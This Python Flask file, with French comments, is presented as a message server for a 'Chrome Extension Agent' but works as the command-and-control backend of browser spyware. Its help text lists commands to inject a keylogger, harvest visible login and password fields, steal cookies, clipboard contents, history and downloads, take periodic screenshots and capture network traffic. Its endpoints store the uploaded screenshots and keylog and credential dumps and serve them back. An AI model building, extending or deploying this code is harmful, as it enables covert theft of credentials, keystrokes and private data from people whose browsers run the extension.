#!/usr/bin/env python3
"""
Serveur HTTP simple pour stocker et récupérer les messages
Utilise Flask pour une API REST simple
"""

from flask import Flask, request, jsonify, send_from_directory
import base64
import datetime
import json
import os
import sys
import threading
import time

app = Flask(__name__)

# Configuration CORS manuelle pour éviter les dépendances
@app.after_request
def after_request(response):
    response.headers.add('Access-Control-Allow-Origin', '*')
    response.headers.add('Access-Control-Allow-Headers', 'Content-Type,Authorization')
    response.headers.add('Access-Control-Allow-Methods', 'GET,PUT,POST,DELETE,OPTIONS')
    return response

# Stockage simple des messages en mémoire avec système de queue
messages = []
message_lock = threading.Lock()
message_counter = 0
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SCREENSHOT_DIR = os.path.join(BASE_DIR, 'screenshots')
DUMP_DIR = os.path.join(BASE_DIR, 'dumps')

os.makedirs(SCREENSHOT_DIR, exist_ok=True)
os.makedirs(DUMP_DIR, exist_ok=True)

def allocate_message_id():
    """Retourne un identifiant unique croissant pour chaque message stocké."""
    global message_counter
    message_counter += 1
    return message_counter

def cleanup_expired_messages():
    """Supprime les messages expirés (plus de 5 secondes)"""
    global messages
    try:
        current_time = datetime.datetime.now()
        
        with message_lock:
            # Garder seulement les messages de moins de 5 secondes
            messages = [msg for msg in messages 
                       if (current_time - datetime.datetime.fromisoformat(msg['timestamp'])).total_seconds() < 5]
        
        # Programmer le prochain nettoyage dans 1 seconde
        threading.Timer(1.0, cleanup_expired_messages).start()
    except Exception as e:
        print(f"Erreur dans cleanup_expired_messages: {e}")
        # Réessayer dans 5 secondes en cas d'erreur
        threading.Timer(5.0, cleanup_expired_messages).start()

# Démarrer le nettoyage automatique
cleanup_expired_messages()

# Système de réponses automatiques
def generate_auto_response(message_text, current_message_count=None):
    """Génère une réponse automatique basée sur le contenu du message"""
    message_lower = message_text.lower().strip()
    
    # Commandes spéciales
    if message_lower in ['hello', 'salut', 'bonjour', 'hi']:
        return "👋 Salut ! Je suis l'agent de l'extension. Comment puis-je vous aider ?"
    
    elif message_lower in [
        'url', 'title', 'cookies', 'tabs', 'screenshot',
        'screenshot_auto_start', 'screenshot_auto_stop',
        'clipboard', 'history', 'downloads', 'geo', 'system',
        'keylog_start', 'keylog_stop', 'keylog_dump',
        'domdump', 'net_start', 'net_stop', 'net_recent', 'net_clear',
        'tab_open', 'tab_close', 'tab_next', 'tab_prev', 'tab_activate', 'tab_duplicate',
        'credentials'
    ]:
        return f"🔄 Commande '{message_lower}' exécutée dans le navigateur..."
    
    elif message_lower in ['status', 'état', 'info']:
        if current_message_count is not None:
            return f"✅ Agent actif - {current_message_count} message(s) en queue"
        else:
            return "✅ Agent actif - Statut disponible"
    
    elif message_lower in ['help', 'aide', '?']:
        return """🤖 Commandes disponibles:

─ Navigation / Infos ─
• url — URL de l'onglet actif
• title — Titre de l'onglet actif
• tabs — Liste des onglets ouverts
• cookies — Cookies du site affiché

─ Capture visuelle ─
• screenshot — Capture instantanée de l'écran
• screenshot_auto_start <s> — Capture périodique toutes les <s> secondes
• screenshot_auto_stop — Arrête la capture périodique

─ Collecte de données ─
• clipboard — Récupère sélection et champ actif (sans invite)
• history — Dernières entrées d'historique (7 jours)
• downloads — Téléchargements récents
• geo — Locale / fuseau + position si autorisée
• system — CPU, mémoire, stockage du poste
• credentials — Collecte inputs login/password visibles

─ Keylogging ─
• keylog_start — Injecte le keylogger dans l'onglet actif
• keylog_stop — Retire le keylogger
• keylog_dump — Sauvegarde les frappes capturées

─ DOM & réseau ─
• domdump [sélecteur] — Extrait le DOM complet ou filtré
• net_start — Démarre la capture réseau
• net_stop — Arrête et sauvegarde la capture réseau
• net_recent — Résumé des derniers évènements réseau
• net_clear — Efface le journal réseau courant

─ Gestion d'onglets ─
• tab_open <url> — Ouvre un nouvel onglet
• tab_close [id|all] — Ferme l'onglet visé (ou tous sauf épinglés)
• tab_next — Passe à l'onglet suivant
• tab_prev — Passe à l'onglet précédent
• tab_activate <index|id> — Active l'onglet ciblé
• tab_duplicate [id] — Duplique l'onglet ciblé ou actif

─ Commandes serveur ─
• hello/salut — Salutation
• status — État de l'agent
• help — Cette aide détaillée
• clear — Efface les messages
• info — Informations sur l'extension"""
    
    elif message_lower in ['info', 'extension', 'about']:
        return """📱 Extension Chrome Agent v1.3
• Système de messages en temps réel
• Réponses automatiques intelligentes
• Queue avec expiration (5s)
• Interface moderne et responsive
Développé avec ❤️"""
    
    elif message_lower in ['clear', 'effacer', 'reset']:
        return "🧹 Messages effacés !"
    
    elif 'merci' in message_lower or 'thanks' in message_lower:
        return "😊 De rien ! C'est un plaisir de vous aider."
    
    elif 'comment' in message_lower and 'ça va' in message_lower:
        return "😊 Ça va très bien, merci ! Et vous ?"
    
    elif 'bye' in message_lower or 'au revoir' in message_lower or 'à bientôt' in message_lower:
        return "👋 Au revoir ! À bientôt !"
    
    # Réponse par défaut pour les messages non reconnus
    return f"🤖 Message reçu: '{message_text}' - Agent en ligne ✅"

@app.route('/api/messages', methods=['GET'])
def get_messages():
    """Récupère tous les messages"""
    with message_lock:
        return jsonify({
            "success": True,
            "messages": messages.copy(),
            "count": len(messages)
        })

@app.route('/api/messages', methods=['POST'])
def add_message():
    """Ajoute un nouveau message"""
    try:
        data = request.get_json()
        message_text = data.get('message', '')
        browser_response = data.get('browser_response')
        
        if not message_text.strip():
            return jsonify({
                "success": False,
                "error": "Message vide"
            }), 400
        
        with message_lock:
            now_iso = datetime.datetime.now().isoformat()
            
            # Gestion spéciale pour les réponses navigateur
            if message_text.startswith('browser:') and browser_response:
                auto_response = {
                    "id": allocate_message_id(),
                    "text": browser_response,
                    "timestamp": now_iso,
                    "sender": "agent",
                    "is_auto_response": True,
                    "is_browser_response": True
                }
                
                messages.append(auto_response)
                if len(messages) > 50:
                    messages.pop(0)
                
                return jsonify({
                    "success": True,
                    "message": {"text": message_text, "sender": "browser"},
                    "auto_response": auto_response
                })
            
            lower_text = message_text.lower().strip()
            
            if lower_text in ['clear', 'effacer', 'reset']:
                messages.clear()
                auto_response = {
                    "id": allocate_message_id(),
                    "text": "🧹 Messages effacés !",
                    "timestamp": now_iso,
                    "sender": "agent",
                    "is_auto_response": True
                }
                messages.append(auto_response)
                
                message = {
                    "id": allocate_message_id(),
                    "text": message_text,
                    "timestamp": now_iso,
                    "sender": request.remote_addr
                }
                
                return jsonify({
                    "success": True,
                    "message": message,
                    "auto_response": auto_response
                })
            
            message = {
                "id": allocate_message_id(),
                "text": message_text,
                "timestamp": now_iso,
                "sender": request.remote_addr
            }
            
            messages.append(message)
            if len(messages) > 50:
                messages.pop(0)
            
            current_count = len(messages)
            auto_response_text = generate_auto_response(message_text, current_count)
            
            auto_response = {
                "id": allocate_message_id(),
                "text": auto_response_text,
                "timestamp": datetime.datetime.now().isoformat(),
                "sender": "agent",
                "is_auto_response": True
            }
            
            messages.append(auto_response)
            if len(messages) > 50:
                messages.pop(0)
        
        return jsonify({
            "success": True,
            "message": message,
            "auto_response": auto_response
        })
        
    except Exception as e:
        return jsonify({
            "success": False,
            "error": str(e)
        }), 500

@app.route('/api/messages', methods=['DELETE'])
def clear_messages():
    """Efface tous les messages"""
    global messages
    with message_lock:
        messages.clear()
    return jsonify({
        "success": True,
        "message": "Messages effacés"
    })

@app.route('/api/screenshots', methods=['POST'])
def save_screenshot():
    """Stocke une capture d'écran envoyée par l'agent et renvoie son URL"""
    try:
        data = request.get_json()
        data_url = (data or {}).get('data_url')
        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S_%f')

        if not data_url or not data_url.startswith('data:image/png;base64,'):
            return jsonify({
                "success": False,
                "error": "Format data_url invalide"
            }), 400

        _, encoded = data_url.split(',', 1)
        binary = base64.b64decode(encoded)

        filename = f"screenshot_{timestamp}.png"
        filepath = os.path.join(SCREENSHOT_DIR, filename)

        with open(filepath, 'wb') as fp:
            fp.write(binary)

        file_url = f"/screenshots/{filename}"
        base_url = request.host_url.rstrip('/')
        full_url = f"{base_url}{file_url}"

        return jsonify({
            "success": True,
            "filename": filename,
            "url": file_url,
            "full_url": full_url
        })
    except Exception as e:
        return jsonify({
            "success": False,
            "error": str(e)
        }), 500

@app.route('/screenshots/<path:filename>', methods=['GET'])
def get_screenshot(filename):
    """Expose les captures d'écran enregistrées"""
    return send_from_directory(SCREENSHOT_DIR, filename, as_attachment=False)

@app.route('/api/dumps', methods=['POST'])
def save_dump():
    """Enregistre un dump texte (DOM, keylog, credentials...) et renvoie son URL"""
    try:
        data = request.get_json() or {}
        content = data.get('content', '')
        if isinstance(content, (dict, list)):
            content = json.dumps(content, ensure_ascii=False, indent=2)
        else:
            content = str(content)
        dump_type = data.get('type', 'dump')
        metadata = data.get('metadata', {})

        if not content:
            return jsonify({
                "success": False,
                "error": "Contenu vide"
            }), 400

        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S_%f')
        safe_type = ''.join(c for c in dump_type if c.isalnum() or c in ('-', '_')) or 'dump'
        target_dir = os.path.join(DUMP_DIR, safe_type)
        os.makedirs(target_dir, exist_ok=True)
        filename = f"{safe_type}_{timestamp}.txt"
        filepath = os.path.join(target_dir, filename)

        with open(filepath, 'w', encoding='utf-8') as fp:
            fp.write(content)
            if metadata:
                fp.write("\n\n# metadata\n")
                fp.write(json.dumps(metadata, ensure_ascii=False, indent=2))

        file_url = f"/dumps/{safe_type}/{filename}"
        full_url = f"{request.host_url.rstrip('/')}{file_url}"

        return jsonify({
            "success": True,
            "filename": filename,
            "url": file_url,
            "full_url": full_url
        })
    except Exception as e:
        return jsonify({
            "success": False,
            "error": str(e)
        }), 500

@app.route('/dumps/<path:filename>', methods=['GET'])
def get_dump(filename):
    """Expose les fichiers de dump enregistrés"""
    return send_from_directory(DUMP_DIR, filename, as_attachment=False)

@app.route('/api/status', methods=['GET'])
def get_status():
    """Retourne le statut du serveur"""
    with message_lock:
        current_count = len(messages)
    return jsonify({
        "success": True,
        "status": "running",
        "message_count": current_count,
        "timestamp": datetime.datetime.now().isoformat()
    })

@app.route('/', methods=['GET'])
def index():
    """Page d'accueil simple"""
    return """
    <html>
    <head><title>Extension Chrome - Serveur de Messages</title></head>
    <body>
        <h1>Serveur de Messages pour Extension Chrome</h1>
        <p>Serveur en cours d'exécution...</p>
        <p>Messages stockés: <span id="count">0</span></p>
        <script>
            fetch('/api/messages')
                .then(r => r.json())
                .then(d => document.getElementById('count').textContent = d.count);
        </script>
    </body>
    </html>
    """

if __name__ == '__main__':
    print("Démarrage du serveur de messages...")
    print("Serveur accessible sur: http://192.168.122.1:5000")
    print("API disponible sur: http://192.168.122.1:5000/api/")
    print("Appuyez sur Ctrl+C pour arrêter")
    
    try:
        app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)
    except KeyboardInterrupt:
        print("\nArrêt du serveur...")
    except Exception as e:
        print(f"Erreur du serveur: {e}")
        print("Redémarrage automatique dans 5 secondes...")
        time.sleep(5)
        # Redémarrer automatiquement
        os.execv(sys.executable, [sys.executable] + sys.argv)
